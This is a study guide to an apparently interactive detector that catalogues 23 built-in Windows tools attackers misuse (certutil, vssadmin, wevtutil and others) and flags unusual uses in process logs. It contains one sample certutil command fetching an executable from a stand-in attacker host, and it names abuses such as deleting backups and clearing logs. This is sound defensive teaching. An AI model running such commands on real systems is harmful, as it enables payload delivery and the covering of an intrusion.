# Study guide: LOLBIN abuse mapper

## In one sentence

A field guide to everyday Windows tools that attackers borrow, with how to spot each one being misused.

## The analogy

A burglar who doesn't bring tools, just uses the ladder and screwdriver already in your shed. Nothing looks out of place, because they belong there. You only catch it by noticing **how** they're being used: a ladder against the bedroom window at 3am.

## How it works

1. **The guide:** 23 built-in tools (certutil, bitsadmin, mshta, rundll32, PowerShell, vssadmin, wevtutil and more). Each has what it's normally for, how it's abused, its ATT&CK technique, the command shapes that are rare in normal use, and a normal and suspicious example.
2. **Check a command:** paste one and it names the borrowed tools and which misuse patterns match.
3. **Scan process events:** every borrowed-tool run is checked and grouped. Anything seen on 5+ days is **routine**; the rest is **unusual**. In the sample, that leaves four lines, all part of the planted attacks.

## Words to know

- **LOLBin ("living off the land" binary):** a built-in, trusted program attackers misuse.
- **LOLBAS:** the public project that catalogues them.
- **certutil:** a certificate tool, often abused to download files.
- **vssadmin:** manages backups (shadow copies); ransomware deletes them.
- **wevtutil:** manages event logs; attackers clear them.
- **ExecutionPolicy Bypass:** a PowerShell option that skips script restrictions.

## The AI-agent angle

- AI agents love built-in tools: they're already installed, signed by Microsoft, allowed by most security controls, and so well documented that a model knows exactly how to use them.
- That's why detection looks at **how** a tool is used, not whether it ran, and separates a two-week habit from something new today.

## Its limits

- A starting set of 23, not a full catalogue.
- Patterns can be dodged with renamed copies or disguises.
- "Routine" means habitual, not approved: a long-running bad habit is still bad.

## Try it

1. Press **Scan the sample two weeks** and read the four unusual lines.
2. Find the admin's daily PowerShell bypass. Why is it labelled routine?
3. Paste `certutil -urlcache -f http://evil.example/a.exe a.exe` into the command checker.

## Check yourself

Q: Why can't you just block certutil or PowerShell?
A: They're needed for normal work. You detect misuse by how they're used.

Q: Why do AI agents favour built-in tools?
A: They're already there, trusted, allowed by security controls, and well documented.

Q: What does "routine" mean in the scan?
A: Seen on five or more days. Habitual, not necessarily safe.
